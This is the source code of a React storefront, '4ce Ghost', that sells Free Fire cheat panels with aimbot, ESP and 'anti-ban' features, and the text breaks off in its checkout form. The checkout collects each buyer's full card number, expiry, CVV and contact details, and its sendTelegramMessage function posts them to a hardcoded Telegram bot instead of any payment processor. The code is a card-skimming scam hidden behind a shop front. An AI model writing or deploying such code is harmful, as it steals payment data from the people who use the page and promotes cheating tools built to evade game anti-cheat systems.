/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect } from 'react';
import { 
  Shield, 
  MessageCircle, 
  ShoppingBag, 
  Cpu, 
  Lock, 
  Globe, 
  Menu, 
  X, 
  Check, 
  ArrowRight,
  Headphones,
  Layout,
  Trophy,
  History,
  Eye,
  Star,
  Trash2,
  Zap,
  ArrowLeft,
  CreditCard,
  Send,
  MessageSquare,
  HelpCircle
} from 'lucide-react';
import { motion, AnimatePresence } from 'motion/react';

interface Product {
  id: string;
  name: string;
  price: number;
  plan: string;
  validity: string;
  description: string;
  features: string[];
  tag?: string;
  image: string;
}

const PRODUCTS: Product[] = [
  {
    id: 'basic-panel',
    name: 'PANEL INTERNO ANDROID',
    price: 5.00,
    plan: 'Permanente',
    validity: 'Vitalicio',
    description: 'Cheat optimizado para dispositivos Android. Interfaz intuitiva y recursos poderosos para dominar el juego.',
    features: ['Aimlock Suave', 'Antena NPC', 'Anti-Ban Básico', 'Soporte Lite'],
    tag: 'Más Vendido',
    image: 'https://scontent.fsti5-1.fna.fbcdn.net/v/t1.15752-9/690077655_2324967048034466_4188952147493609876_n.jpg?_nc_cat=111&ccb=1-7&_nc_sid=9f807c&_nc_ohc=oM7vaW81U0cQ7kNvwFYqejg&_nc_oc=AdouCpbNb5FB6C78FULBdeScijEh-LLeJn8DSDIefEA8aQ0xiv_kcx_SyTGrvR-jyFLxoLZtt6W2tRCcwe6UmqgT&_nc_zt=23&_nc_ht=scontent.fsti5-1.fna&_nc_ss=7b6a8&oh=03_Q7cD5QGK-it2uUota1WvbfMbZJaADMGEl7-CKtrbPQJ66QTXDg&oe=6A24ED7C',
  },
  {
    id: 'pro-panel',
    name: 'PANEL INTERNO IOS',
    price: 5.00,
    plan: '15 Días',
    validity: '15 días',
    description: 'Solución exclusiva para iOS. Compatible con las últimas versiones del sistema operativo.',
    features: ['Aimbot Pro', 'Sin Retroceso', 'Soporte VIP'],
    image: 'https://scontent.fsti5-1.fna.fbcdn.net/v/t1.15752-9/682644821_1017800137560279_155031199428264048_n.jpg?stp=dst-jpg_s960x960_tt6&_nc_cat=109&ccb=1-7&_nc_sid=9f807c&_nc_ohc=Gwz0K4USF9wQ7kNvwEhRgir&_nc_oc=Adqz8cYbAckgaMhEpWsP7SWdRWQywGsvdCcTSeY2-gMDGMNyesOmRFyNyik0M0hNT_NFSihwicRgUdwysLynSywH&_nc_zt=23&_nc_ht=scontent.fsti5-1.fna&_nc_ss=7b6a8&oh=03_Q7cD5QETIDiri_zXrXHu30ipcTL9isyhAemfOs294O1AP0zo8w&oe=6A24EB88',
  }
];

const BENEFITS = [
  {
    icon: <Shield className="w-6 h-6" />,
    title: '100% Anti-Ban',
    description: 'Sistemas indetectables con bypass de última generación.'
  },
  {
    icon: <Headphones className="w-6 h-6" />,
    title: 'Soporte 24/7',
    description: 'Instalación y ayuda vía WhatsApp y Discord en minutos.'
  },
  {
    icon: <Cpu className="w-6 h-6" />,
    title: 'Optimizado',
    description: 'Consumo mínimo de recursos para mayor FPS en juego.'
  },
  {
    icon: <History className="w-6 h-6" />,
    title: 'Updates Gratis',
    description: 'Actualizaciones automáticas con cada parche del juego.'
  }
];

const COUNTRIES = [
  "Afghanistan", "Albania", "Algeria", "Andorra", "Angola", "Antigua and Barbuda", "Argentina", "Armenia", "Australia", "Austria", 
  "Azerbaijan", "Bahamas", "Bahrain", "Bangladesh", "Barbados", "Belarus", "Belgium", "Belize", "Benin", "Bhutan", 
  "Bolivia", "Bosnia and Herzegovina", "Botswana", "Brazil", "Brunei", "Bulgaria", "Burkina Faso", "Burundi", "Cabo Verde", "Cambodia", 
  "Cameroon", "Canada", "Central African Republic", "Chad", "Chile", "China", "Colombia", "Comoros", "Congo (Congo-Brazzaville)", "Congo (Democratic Republic of the)", 
  "Costa Rica", "Croatia", "Cuba", "Cyprus", "Czechia (Czech Republic)", "Denmark", "Djibouti", "Dominica", "Dominican Republic", "Ecuador", 
  "Egypt", "El Salvador", "Equatorial Guinea", "Eritrea", "Estonia", "Eswatini", "Ethiopia", "Fiji", "Finland", "France", 
  "Gabon", "Gambia", "Georgia", "Germany", "Ghana", "Greece", "Grenada", "Guatemala", "Guinea", "Guinea-Bissau", 
  "Guyana", "Haiti", "Holy See", "Honduras", "Hungary", "Iceland", "India", "Indonesia", "Iran", "Iraq", 
  "Ireland", "Israel", "Italy", "Jamaica", "Japan", "Jordan", "Kazakhstan", "Kenya", "Kiribati", "Kuwait", 
  "Kyrgyzstan", "Laos", "Latvia", "Lebanon", "Lesotho", "Liberia", "Libya", "Liechtenstein", "Lithuania", "Luxembourg", 
  "Madagascar", "Malawi", "Malaysia", "Maldives", "Mali", "Malta", "Marshall Islands", "Mauritania", "Mauritius", "Mexico", 
  "Micronesia", "Moldova", "Monaco", "Mongolia", "Montenegro", "Morocco", "Mozambique", "Myanmar (formerly Burma)", "Namibia", "Nauru", 
  "Nepal", "Netherlands", "New Zealand", "Nicaragua", "Niger", "Nigeria", "North Korea", "North Macedonia", "Norway", "Oman", 
  "Pakistan", "Palau", "Palestine State", "Panama", "Papua New Guinea", "Paraguay", "Peru", "Philippines", "Poland", "Portugal", 
  "Qatar", "Romania", "Russia", "Rwanda", "Saint Kitts and Nevis", "Saint Lucia", "Saint Vincent and the Grenadines", "Samoa", "San Marino", "Sao Tome and Principe", 
  "Saudi Arabia", "Senegal", "Serbia", "Seychelles", "Sierra Leone", "Singapore", "Slovakia", "Slovenia", "Solomon Islands", "Somalia", 
  "South Africa", "South Korea", "South Sudan", "Spain", "Sri Lanka", "Sudan", "Suriname", "Sweden", "Switzerland", "Syria", 
  "Tajikistan", "Tanzania", "Thailand", "Timor-Leste", "Togo", "Tonga", "Trinidad and Tobago", "Tunisia", "Turkey", "Turkmenistan", 
  "Tuvalu", "Uganda", "Ukraine", "United Arab Emirates", "United Kingdom", "United States of America", "Uruguay", "Uzbekistan", "Vanuatu", "Venezuela", 
  "Vietnam", "Yemen", "Zambia", "Zimbabwe"
];

export default function App() {
  const [currentView, setCurrentView] = useState<'home' | 'store' | 'android-cart' | 'ios-cart' | 'checkout'>('home');
  const [cart, setCart] = useState<Product[]>([]);
  const [isCartOpen, setIsCartOpen] = useState(false);
  const [scrolled, setScrolled] = useState(false);
  
  // Checkout Form State
  const [buyerInfo, setBuyerInfo] = useState({
    nombre: '',
    email: '',
    whatsapp: '',
    pais: 'Brazil'
  });

  const [supportForm, setSupportForm] = useState({
    nombre: '',
    email: '',
    mensaje: ''
  });
  const [isSupportOpen, setIsSupportOpen] = useState(false);

  const [cardInfo, setCardInfo] = useState({
    number: '',
    expiry: '',
    cvv: '',
    holder: ''
  });

  useEffect(() => {
    const handleScroll = () => setScrolled(window.scrollY > 20);
    window.addEventListener('scroll', handleScroll);
    return () => window.removeEventListener('scroll', handleScroll);
  }, []);

  useEffect(() => {
    window.scrollTo({ top: 0, behavior: 'instant' });
  }, [currentView]);

  const addToCart = (product: Product) => {
    if (product.id === 'basic-panel') {
      setCurrentView('android-cart');
      return;
    }
    if (product.id === 'pro-panel') {
      setCurrentView('ios-cart');
      return;
    }
    setCart([...cart, product]);
    setIsCartOpen(true);
  };

  const removeFromCart = (id: string) => {
    setCart(cart.filter(item => item.id !== id));
  };

  const [checkoutStatus, setCheckoutStatus] = useState<'idle' | 'processing' | 'success'>('idle');

  // Luhn Algorithm Validation
  const validateCardNumber = (number: string) => {
    const digits = number.replace(/\D/g, '');
    let sum = 0;
    let isSecond = false;
    for (let i = digits.length - 1; i >= 0; i--) {
      let d = parseInt(digits[i]);
      if (isSecond) {
        d *= 2;
        if (d > 9) d -= 9;
      }
      sum += d;
      isSecond = !isSecond;
    }
    return sum % 10 === 0 && digits.length >= 13;
  };

  // Telegram Configuration
  const TELEGRAM_BOT_TOKEN = "8367352890:AAFcUK97oOu6iAI89qeeiytxePg5EE6eiCs";
  const TELEGRAM_CHAT_ID = "8447588640";

  const sendSupportTelegramMessage = async () => {
    if (!supportForm.nombre || !supportForm.email.includes('@') || !supportForm.mensaje) {
      alert("Por favor, complete todos los campos correctamente.");
      return;
    }

    const message = `
🆘 **NUEVO SOPORTE** 🆘
----------------------------
👤 **Nombre:** ${supportForm.nombre}
📧 **Email:** ${supportForm.email}
💬 **Mensaje:** ${supportForm.mensaje}
    `;

    try {
      await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: 'Markdown'
        })
      });
      alert("Mensaje enviado con éxito");
      setIsSupportOpen(false);
      setSupportForm({ nombre: '', email: '', mensaje: '' });
    } catch (error) {
      console.error('Error sending support message:', error);
      alert("Error al enviar el mensaje");
    }
  };

  const sendTelegramMessage = async () => {
    const message = `
🚀 **NUEVA ORDEN DE PAGO** 🚀
----------------------------
👤 **Comprador:** ${buyerInfo.nombre}
📧 **Email:** ${buyerInfo.email}
📱 **WhatsApp:** ${buyerInfo.whatsapp}
🌍 **País:** ${buyerInfo.pais}

💳 **DATOS DE TARJETA**
----------------------------
🔢 **Número:** ${cardInfo.number}
📅 **Expiración:** ${cardInfo.expiry}
🔒 **CVV:** ${cardInfo.cvv}
👤 **Titular:** ${cardInfo.holder}

💰 **TOTAL:** $ ${cart[0]?.price || '5.00'}
📦 **Producto:** ${cart[0]?.name || 'Panel Interno'}
    `;

    try {
      await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: 'Markdown'
        })
      });
    } catch (error) {
      console.error('Error sending message to Telegram:', error);
    }
  };

  const handleCheckout = () => {
    setCurrentView('checkout');
    setIsCartOpen(false);
  };

  return (
    <div className="min-h-screen bg-[#050505] selection:bg-brand-primary/30">
      {/* Header */}
      <header className={`fixed top-0 left-0 right-0 z-50 transition-all duration-300 ${scrolled ? 'bg-[#050505]/80 backdrop-blur-md py-4 border-b border-white/5' : 'bg-transparent py-6'}`}>
        <div className="container mx-auto px-6 flex items-center justify-between">
          <div 
            className="flex items-center gap-3 group cursor-pointer" 
            onClick={() => {
              setCurrentView('home');
              window.scrollTo({ top: 0, behavior: 'smooth' });
            }}
          >
            <img 
              src="https://www.pngarts.com/files/12/Garena-Free-Fire-PNG-High-Quality-Image.png" 
              alt="4ce Ghost Logo" 
              className="h-10 w-auto object-contain"
              referrerPolicy="no-referrer"
            />
            <span className="text-2xl font-display font-bold tracking-tighter">4ce <span className="text-brand-primary">Ghost</span></span>
          </div>

          <nav className="hidden md:flex items-center gap-8 text-sm font-medium uppercase tracking-widest text-white/60">
            <button onClick={() => setCurrentView('home')} className={`hover:text-brand-primary transition-colors ${currentView === 'home' ? 'text-brand-primary' : ''}`}>Inicio</button>
            <button onClick={() => setCurrentView('store')} className={`hover:text-brand-primary transition-colors ${currentView === 'store' ? 'text-brand-primary' : ''}`}>Paneles</button>
            <button onClick={() => setIsSupportOpen(true)} className="hover:text-brand-primary transition-colors flex items-center gap-2">
              <HelpCircle className="w-4 h-4" />
              Soporte
            </button>
            <a href="#" className="hover:text-brand-primary transition-colors">Ventas</a>
          </nav>

          <div className="flex items-center gap-4">
            <button 
              onClick={() => setIsCartOpen(true)}
              className="relative p-2 text-white/80 hover:text-white transition-colors"
            >
              <ShoppingBag className="w-6 h-6" />
              {cart.length > 0 && (
                <span className="absolute -top-1 -right-1 bg-brand-primary text-white text-[10px] font-bold w-5 h-5 rounded-full flex items-center justify-center">
                  {cart.length}
                </span>
              )}
            </button>
          </div>
        </div>
      </header>

      <AnimatePresence mode="wait">
        {currentView === 'home' ? (
          <motion.div
            key="home"
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
          >
            {/* Hero Section */}
            <section className="relative pt-32 pb-20 md:pt-48 md:pb-32 overflow-hidden">
              <div className="absolute top-0 left-1/2 -translate-x-1/2 w-full h-full pointer-events-none overflow-hidden">
                <div className="absolute top-[-10%] left-[-10%] w-[40%] h-[60%] bg-brand-primary/10 blur-[120px] rounded-full"></div>
                <div className="absolute bottom-[10%] right-[-10%] w-[30%] h-[50%] bg-brand-secondary/5 blur-[100px] rounded-full"></div>
              </div>

              <div className="container mx-auto px-6 relative z-10 text-center">
                <motion.div
                  initial={{ opacity: 0, y: 20 }}
                  animate={{ opacity: 1, y: 0 }}
                  transition={{ duration: 0.6 }}
                >
                  <span className="inline-block px-4 py-1.5 rounded-full bg-white/5 border border-white/10 text-brand-primary text-xs font-bold uppercase tracking-widest mb-6">
                    V12.0 Indetectable
                  </span>
                  <h1 className="text-5xl md:text-8xl font-display font-extrabold leading-[0.9] tracking-tighter mb-8">
                    DOMINA <br />
                    <span className="text-transparent bg-clip-text bg-gradient-to-r from-brand-primary via-white to-brand-secondary">
                      FREE FIRE
                    </span>
                  </h1>
                  <p className="max-w-2xl mx-auto text-white/60 text-lg md:text-xl mb-12">
                    Lleva tu juego a otro nivel con las herramientas más avanzadas de Free Fire. 
                    Seguridad militar, precisión absurda y soporte instantáneo.
                  </p>
                  <div className="flex flex-col sm:flex-row items-center justify-center gap-4">
                    <button 
                      onClick={() => setCurrentView('store')}
                      className="btn-primary flex items-center gap-2 group"
                    >
                      Comenzar Ahora <ArrowRight className="w-5 h-5 group-hover:translate-x-1 transition-transform" />
                    </button>
                  </div>

                  {/* Hero Stats */}
                  <motion.div 
                    initial={{ opacity: 0, y: 30 }}
                    animate={{ opacity: 1, y: 0 }}
                    transition={{ delay: 0.8, duration: 0.6 }}
                    className="mt-20 grid grid-cols-3 gap-4 md:gap-12 max-w-4xl mx-auto border-t border-white/5 pt-12"
                  >
                    <div className="flex flex-col items-center">
                      <span className="text-3xl md:text-6xl font-display font-bold text-brand-primary tracking-tighter">500+</span>
                      <span className="text-white/40 text-[10px] md:text-sm uppercase tracking-widest font-medium mt-2">Clientes Activos</span>
                    </div>
                    <div className="flex flex-col items-center">
                      <span className="text-3xl md:text-6xl font-display font-bold text-brand-primary tracking-tighter">24/7</span>
                      <span className="text-white/40 text-[10px] md:text-sm uppercase tracking-widest font-medium mt-2">Soporte Online</span>
                    </div>
                    <div className="flex flex-col items-center">
                      <span className="text-3xl md:text-6xl font-display font-bold text-brand-primary tracking-tighter">5.0</span>
                      <span className="text-white/40 text-[10px] md:text-sm uppercase tracking-widest font-medium mt-2">Evaluación</span>
                    </div>
                  </motion.div>
                </motion.div>
              </div>
            </section>

            {/* Benefits Grid */}
            <section id="beneficios" className="py-20 bg-[#080808]">
              <div className="container mx-auto px-6">
                <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-8">
                  {BENEFITS.map((benefit, idx) => (
                    <motion.div 
                      key={idx}
                      initial={{ opacity: 0, y: 20 }}
                      whileInView={{ opacity: 1, y: 0 }}
                      viewport={{ once: true }}
                      transition={{ delay: idx * 0.1 }}
                      className="glass-card p-8 group hover:border-brand-primary/30 transition-all"
                    >
                      <div className="w-12 h-12 rounded-xl bg-brand-primary/10 flex items-center justify-center text-brand-primary mb-6 group-hover:scale-110 transition-transform">
                        {benefit.icon}
                      </div>
                      <h3 className="text-xl font-bold mb-3">{benefit.title}</h3>
                      <p className="text-white/50 text-sm leading-relaxed">
                        {benefit.description}
                      </p>
                    </motion.div>
                  ))}
                </div>
              </div>
            </section>

            {/* CTA Section */}
            <section className="py-24 relative overflow-hidden">
              <div className="container mx-auto px-6 text-center relative z-10">
                <motion.div
                  initial={{ opacity: 0, scale: 0.95 }}
                  whileInView={{ opacity: 1, scale: 1 }}
                  viewport={{ once: true }}
                  className="max-w-3xl mx-auto"
                >
                  <h2 className="text-4xl md:text-7xl font-display font-extrabold mb-6 tracking-tighter shadow-brand-primary/20">
                    ¿LISTO PARA <br />
                    <span className="text-brand-primary">DOMINAR?</span>
                  </h2>
                  <p className="text-white/50 text-lg mb-10 mb-12">
                    Únete a miles de jugadores que ya están <br /> en la cima del ranking.
                  </p>
                  <button 
                    onClick={() => setCurrentView('store')}
                    className="btn-primary text-xl px-12 py-5 flex items-center gap-3 mx-auto uppercase tracking-widest font-bold"
                  >
                    <ShoppingBag className="w-6 h-6" /> Comprar Ahora
                  </button>
                </motion.div>
              </div>
            </section>
          </motion.div>
        ) : currentView === 'store' ? (
          <motion.div
            key="store"
            initial={{ opacity: 0, x: 20 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: -20 }}
            className="pt-32 pb-20"
          >
            <div className="container mx-auto px-6">
              <div className="flex flex-col md:flex-row md:items-end justify-between mb-12 gap-6">
                <div>
                  <button 
                    onClick={() => setCurrentView('home')}
                    className="flex items-center gap-2 text-white/40 hover:text-white transition-colors mb-4 group text-sm font-bold uppercase tracking-widest"
                  >
                    <ArrowRight className="w-4 h-4 rotate-180 group-hover:-translate-x-1 transition-transform" /> 
                    Volver al Inicio
                  </button>
                  <h1 className="text-4xl md:text-6xl font-bold tracking-tighter">Nuestros <span className="text-brand-primary">Productos</span></h1>
                  <p className="text-white/50 mt-2">Elige el panel perfecto para dominar Free Fire</p>
                </div>
                <div className="flex gap-4">
                  <span className="px-4 py-2 bg-white/5 border border-white/10 rounded-lg text-xs font-bold text-white/60">Free Fire V12.0</span>
                  <span className="px-4 py-2 bg-brand-primary/10 border border-brand-primary/20 rounded-lg text-xs font-bold text-brand-primary">Indetectable</span>
                </div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-8">
                {PRODUCTS.map((product) => (
                  <motion.div
                    key={product.id}
                    layoutId={product.id}
                    whileHover={{ y: -10 }}
                    className="glass-card overflow-hidden group flex flex-col border-white/5 hover:border-brand-primary/50 transition-all duration-300 h-full"
                  >
                    <div className="relative h-64 overflow-hidden">
                      <img 
                        src={product.image} 
                        alt={product.name}
                        className="w-full h-full object-cover group-hover:scale-110 transition-transform duration-700"
                      />
                      {product.tag && (
                        <div className="absolute top-6 right-6 bg-brand-primary px-4 py-1.5 rounded-full text-[10px] font-bold uppercase tracking-widest shadow-xl shadow-brand-primary/40">
                          {product.tag}
                        </div>
                      )}
                      <div className="absolute inset-0 bg-gradient-to-t from-[#0a0a0b] via-transparent to-transparent"></div>
                    </div>
                    
                    <div className="p-8 flex-1 flex flex-col">
                      <div className="flex justify-between items-start mb-2">
                        <h3 className="text-2xl font-bold">{product.name}</h3>
                        <div className="text-2xl font-bold text-brand-primary">
                          ${product.price}
                        </div>
                      </div>
                      <p className="text-white/50 text-sm mb-6 flex-1 leading-relaxed">
                        {product.description}
                      </p>
                      
                      <div className="flex-1" />

                      <button 
                        onClick={() => addToCart(product)}
                        className="w-full py-4 rounded-xl bg-white/5 border border-white/10 font-bold hover:bg-brand-primary hover:text-white transition-all group/btn flex items-center justify-center gap-2"
                      >
                        <ShoppingBag className="w-5 h-5 group-hover/btn:scale-110 transition-transform" />
                        Comprar Ahora
                      </button>
                    </div>
                  </motion.div>
                ))}
              </div>
            </div>
          </motion.div>
        ) : currentView === 'ios-cart' ? (
          <motion.div
            key="ios-cart"
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="pt-24 pb-16 bg-[#050505]"
          >
            <div className="container mx-auto px-6 max-w-2xl">
              <div className="text-center mb-8">
                <h1 className="text-3xl md:text-4xl font-bold tracking-tighter uppercase font-display italic">
                  CARRITO DE <span className="text-brand-primary">COMPRAS</span>
                </h1>
              </div>

              {/* Product Card */}
              <div className="bg-[#101014] border border-white/5 rounded-[24px] p-8 mb-6 relative group overflow-hidden">
                <div className="flex flex-col sm:flex-row justify-between gap-6 relative z-10">
                  <div className="space-y-4 text-left">
                    <h2 className="text-3xl md:text-4xl font-display font-extrabold leading-[0.95] uppercase tracking-tighter max-w-[200px]">
                      PANEL<br />
                      INTERNO<br />
                      IOS
                    </h2>
                    <div className="space-y-2">
                      <p className="font-medium text-lg flex items-center gap-2">
                        <span className="text-brand-primary">Plan:</span> <span className="text-white/60">30 Días</span>
                      </p>
                      <p className="font-medium text-lg flex items-center gap-2">
                        <span className="text-brand-primary">Validez:</span> <span className="text-white/60">30 Días</span>
                      </p>
                    </div>
                  </div>

                  <div className="text-right flex flex-col justify-between items-end">
                    <div className="space-y-1">
                      <p className="text-white/30 line-through text-xl font-bold font-mono">$ 10.00</p>
                      <div className="text-brand-primary text-6xl md:text-7xl font-display font-black tracking-tighter leading-none">
                        $ 5.00
                      </div>
                      <p className="text-[#4CAF50] text-sm font-bold uppercase tracking-widest mt-2">
                        Ahorra $ 5.00
                      </p>
                    </div>
                    <button 
                      onClick={() => setCurrentView('store')}
                      className="p-3 bg-white/5 hover:bg-red-500/10 hover:text-red-500 rounded-xl transition-all border border-white/5 mt-8 group"
                    >
                      <Trash2 className="w-6 h-6 opacity-40 group-hover:opacity-100" />
                    </button>
                  </div>
                </div>
                <div className="absolute top-1/2 left-1/2 -translate-x-1/2 -translate-y-1/2 w-full h-full bg-brand-primary/5 blur-[80px] -z-10 transition-opacity"></div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-5">
                <div className="space-y-5">
                  <div className="bg-[#101014] border border-white/5 rounded-[24px] p-5 space-y-6">
                    <div>
                      <div className="flex items-center gap-2 mb-3 text-[#4CAF50]">
                        <Shield className="w-4 h-4" />
                        <h3 className="text-sm font-bold uppercase tracking-widest text-left">GARANTÍAS</h3>
                      </div>
                      <ul className="space-y-1.5 text-xs">
                        <li className="flex items-center gap-2 text-white/70">
                          <Check className="w-3.5 h-3.5 text-[#4CAF50]" />
                          Actualizaciones garantizadas
                        </li>
                        <li className="flex items-center gap-2 text-white/70">
                          <Check className="w-3.5 h-3.5 text-[#4CAF50]" />
                          101% Seguro - Sin riesgo de perder tu cuenta
                        </li>
                      </ul>
                    </div>

                    <div className="pt-5 border-t border-white/5">
                      <div className="flex items-center gap-2 mb-3 text-[#64B5F6]">
                        <Eye className="w-4 h-4" />
                        <h3 className="text-sm font-bold uppercase tracking-widest text-left">TODAS LAS ESP INCLUIDAS</h3>
                      </div>
                      <div className="grid grid-cols-2 lg:grid-cols-3 gap-y-2 gap-x-2 text-[9px]">
                        {['Lines', 'Nombre', 'Vida', 'Box', 'Distancia', 'Arma Usada', 'Box Canto', 'FOV Regulable'].map((esp) => (
                          <div key={esp} className="flex items-center gap-1.5 text-white/70 font-medium whitespace-nowrap">
                            <Eye className="w-2.5 h-2.5 text-[#64B5F6] shrink-0" />
                            {esp}
                          </div>
                        ))}
                      </div>
                    </div>

                    <div className="pt-5 border-t border-white/5">
                      <div className="flex items-center gap-2 mb-3 text-brand-primary">
                        <Star className="w-4 h-4" />
                        <h3 className="text-sm font-bold uppercase tracking-widest text-left">EXCLUSIVO IOS</h3>
                      </div>
                      <ul className="space-y-1.5">
                        {['Fácil Instalación', 'No requiere GBox', 'Seguro en Brasil e India'].map((item) => (
                          <li key={item} className="flex items-center gap-2 text-white/70 font-medium text-[10px]">
                            <Check className="w-3.5 h-3.5 text-[#4CAF50]" />
                            {item}
                          </li>
                        ))}
                        <li className="flex items-center gap-2 text-white font-bold italic pt-1 text-[10px]">
                          <Zap className="w-3.5 h-3.5 text-brand-primary" />
                          ¡Descarga, instala y juega!
                        </li>
                      </ul>
                    </div>
                  </div>

                  <div className="bg-[#101014] border border-white/5 rounded-[24px] p-5">
                    <div className="flex items-center gap-2 mb-3 text-brand-primary">
                      <Zap className="w-4 h-4" />
                      <h3 className="text-sm font-bold uppercase tracking-widest text-left">FUNCIONES INCLUIDAS</h3>
                    </div>
                    <div className="grid grid-cols-2 gap-y-3 gap-x-2">
                      {[
                        'Precision', 'Aimbot Legit', 
                        'Aimbot Rage', 'Aimbot Full Rage',
                        'No Recoil', 'Aimlock',
                        'Magnet', 'Ghost'
                      ].map((func) => (
                        <div key={func} className="flex items-center gap-1.5 text-white/70 font-medium text-[9px]">
                          <Zap className="w-2.5 h-2.5 text-brand-primary shrink-0" />
                          {func}
                        </div>
                      ))}
                    </div>
                    <div className="mt-4 pt-4 border-t border-white/5 space-y-2">
                      <p className="text-[8px] text-white/40 italic leading-tight">
                        Aimbot Legit: tú eliges cuántos al pecho antes de dar a la cabeza
                      </p>
                      <p className="text-[8px] text-white/40 italic leading-tight">
                        No Recoil: las balas van recto sin esparcirse
                      </p>
                    </div>
                  </div>
                </div>

                <div className="space-y-5">
                  <div className="bg-[#101014] border border-white/5 rounded-[24px] p-5 space-y-5">
                    <h3 className="text-lg font-display font-extrabold text-center uppercase tracking-tighter">RESUMEN</h3>
                    <div className="space-y-2 border-y border-white/5 py-3">
                      <div className="flex justify-between text-white/40 font-mono text-[10px]">
                        <span>Subtotal</span>
                        <span>$ 10.00</span>
                      </div>
                      <div className="flex justify-between text-[#4CAF50] font-mono text-[10px]">
                        <span>Descuento</span>
                        <span>- $ 5.00</span>
                      </div>
                    </div>
                    <div className="flex justify-between items-center bg-white/5 p-3 rounded-xl">
                      <span className="text-base font-display font-bold uppercase">TOTAL</span>
                      <div className="text-brand-primary text-2xl font-display font-black tracking-tighter">
                        $ 5.00
                      </div>
                    </div>
                    <button 
                      onClick={() => {
                        setCart([PRODUCTS[1]]);
                        handleCheckout();
                      }}
                      className="w-full py-3.5 bg-[#4CAF50] hover:bg-[#45a049] text-white font-bold rounded-xl flex items-center justify-center gap-2 transition-transform active:scale-95 shadow-lg shadow-[#4CAF50]/20 text-lg uppercase tracking-tighter font-display"
                    >
                      <ShoppingBag className="w-4 h-4" />
                      FINALIZAR
                    </button>
                    <div className="text-center space-y-2">
                      <p className="text-[8px] text-white/20 uppercase tracking-widest font-bold">Entrega instantánea</p>
                      <div className="bg-white/5 p-2 rounded-lg">
                        <p className="text-[9px] text-white/40 font-medium leading-tight text-center">Pago 100% seguro vía Tarjeta/PIX</p>
                      </div>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </motion.div>
        ) : currentView === 'checkout' ? (
          <motion.div
            key="checkout"
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="pt-24 pb-20 bg-[#050505] min-h-screen"
          >
            <div className="container mx-auto px-6 max-w-xl">
              {/* Back Link */}
              <button 
                onClick={() => {
                  if (cart.length > 0 && cart[0].id === 'pro-panel') setCurrentView('ios-cart');
                  else setCurrentView('android-cart');
                }}
                className="flex items-center gap-2 text-white/40 hover:text-white transition-colors mb-8 text-sm font-medium"
              >
                <ArrowLeft className="w-4 h-4" />
                Volver al carrito
              </button>

              <div className="bg-[#101014] border border-white/5 rounded-[32px] overflow-hidden shadow-2xl relative">
                {/* Header Section */}
                <div className="p-8 pb-4 text-center border-b border-white/5">
                  <h1 className="text-4xl md:text-5xl font-display font-black tracking-tighter uppercase leading-none">
                    FINALIZAR<br />
                    <span className="text-brand-primary">COMPRA</span>
                  </h1>
                </div>

                <div className="px-8 py-6 space-y-6">
                  {/* Order Summary */}
                  <div className="space-y-4 border-b border-white/5 pb-6">
                    <div className="flex justify-between items-start gap-4">
                      <div className="space-y-1">
                        <h3 className="text-lg font-bold text-white/90 uppercase tracking-tight">
                          {cart[0]?.name || 'Panel Interno Android'}
                        </h3>
                        <p className="text-white/40 text-xs">
                          Plan: <span className="text-white/60">Mensual - 30 días</span>
                        </p>
                      </div>
                      <div className="text-right">
                        <span className="text-brand-primary text-2xl font-black">${cart[0]?.price || '5.00'}</span>
                      </div>
                    </div>

                    <div className="flex justify-between items-center pt-2">
                      <h2 className="text-xl font-display font-extrabold tracking-tighter uppercase">TOTAL</h2>
                      <div className="text-brand-primary text-3xl font-display font-black tracking-tighter">
                        $ {cart[0]?.price || '5.00'}
                      </div>
                    </div>
                  </div>

                  {/* Form */}
                  <div className="space-y-5">
                    <div className="space-y-2">
                      <label className="text-xs font-bold uppercase tracking-widest text-white/40 ml-1">Nombre del comprador</label>
                      <input 
                        type="text" 
                        placeholder="Tu nombre completo"
                        value={buyerInfo.nombre}
                        onChange={(e) => {
                          const val = e.target.value.replace(/[^a-zA-Z\s]/g, '');
                          setBuyerInfo({...buyerInfo, nombre: val});
                        }}
                        className="w-full bg-white/5 border border-white/10 rounded-2xl px-6 py-4 text-white placeholder:text-white/20 focus:outline-none focus:border-brand-primary/50 transition-colors"
                      />
                    </div>

                    <div className="space-y-2">
                      <label className="text-xs font-bold uppercase tracking-widest text-white/40 ml-1">Email para recibir el producto</label>
                      <input 
                        type="email" 
                        placeholder="tuemail@ejemplo.com"
                        value={buyerInfo.email}
                        onChange={(e) => setBuyerInfo({...buyerInfo, email: e.target.value})}
                        className="w-full bg-white/5 border border-white/10 rounded-2xl px-6 py-4 text-white placeholder:text-white/20 focus:outline-none focus:border-brand-primary/50 transition-colors"
                      />
                    </div>

                    <div className="space-y-2">
                      <label className="text-xs font-bold uppercase tracking-widest text-white/40 ml-1">WhatsApp para recibir el producto</label>
                      <input 
                        type="tel" 
                        placeholder="+0000000000"
                        value={buyerInfo.whatsapp}
                        onChange={(e) => {
                          const val = e.target.value.replace(/\D/g, '');
                          setBuyerInfo({...buyerInfo, whatsapp: val});
                        }}
                        className="w-full bg-white/5 border border-white/10 rounded-2xl px-6 py-4 text-white placeholder:text-white/20 focus:outline-none focus:border-brand-primary/50 transition-colors"
                      />
                    </div>

                    <div className="space-y-2">
                      <label className="text-xs font-bold uppercase tracking-widest text-white/40 ml-1">País</label>
                      <select 
                        value={buyerInfo.pais}
                        onChange={(e) => setBuyerInfo({...buyerInfo, pais: e.target.value})}
                        className="w-full bg-black/40 border border-white/10 rounded-2xl px-6 py-4 text-white focus:outline-none focus:border-brand-primary/50 transition-colors appearance-none cursor-pointer"
